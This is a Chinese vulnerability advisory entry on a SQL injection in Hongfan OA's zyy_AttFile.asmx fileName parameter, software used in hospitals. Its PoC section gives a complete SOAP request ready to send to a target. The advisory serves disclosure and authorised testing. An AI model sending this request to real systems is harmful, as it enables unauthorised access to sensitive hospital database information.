---
title: 红帆 OA zyy_AttFile.asmx 文件 fileName 参数 SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 红帆
product: 红帆OA
published: '2023-06-30'
poc: Public
language: http
source: https://gobysec.net/updates#Hongfan
biupoc_url: https://poc.biu.life/ti/Ec2pUyiuDSPwLuh1VnG36asmxHWP7-a6lixp1Maa0WZGSE8aaxUNiRfUPv50dIdw69MirJSpDcx00SC_nj6-stfcJEd7Lux35CptD75Dm8NOm49BjfPo1ESxnHdP
references:
- https://gobysec.net/updates#Hongfan
---

# 红帆 OA zyy_AttFile.asmx 文件 fileName 参数 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Ec2pUyiuDSPwLuh1VnG36asmxHWP7-a6lixp1Maa0WZGSE8aaxUNiRfUPv50dIdw69MirJSpDcx00SC_nj6-stfcJEd7Lux35CptD75Dm8NOm49BjfPo1ESxnHdP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：红帆OA
- **收录日期**：2023-06-30
- **PoC 状态**：Public

## 描述

红帆OA是红帆科技基于微软.NET最新技术开发的信息管理平台,红帆oa系统为医院提供oA功能，完成信息发布、流程审批、公文管理、日程管理、工作安排、文件传递、在线沟通等行政办公业务。红帆协同办公系统是国内最专业、成功案例最多的医院OA。红帆iOffice医院版存在SQL注入漏洞，攻击者可利用该漏洞获取数据库敏感信息。

## PoC

```http
POST /iOffice/prg/interface/zyy_AttFile.asmx HTTP/1.1
Host: 
Content-Type: text/xml
Content-Length: 388

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope
    xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
    xmlns:xsd="http://www.w3.org/2001/XMLSchema"
    xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
    <soap:Body>
        <GetFileAtt
            xmlns="http://tempuri.org/">
            <fileName>%</fileName>
        </GetFileAtt>
    </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2023/2023_红帆-oa-zyy-attfile-asmx-文件-filename-参数-sql-注入漏洞.http`](../../pocs/2023/2023_红帆-oa-zyy-attfile-asmx-文件-filename-参数-sql-注入漏洞.http)


## 参考链接

- https://gobysec.net/updates#Hongfan
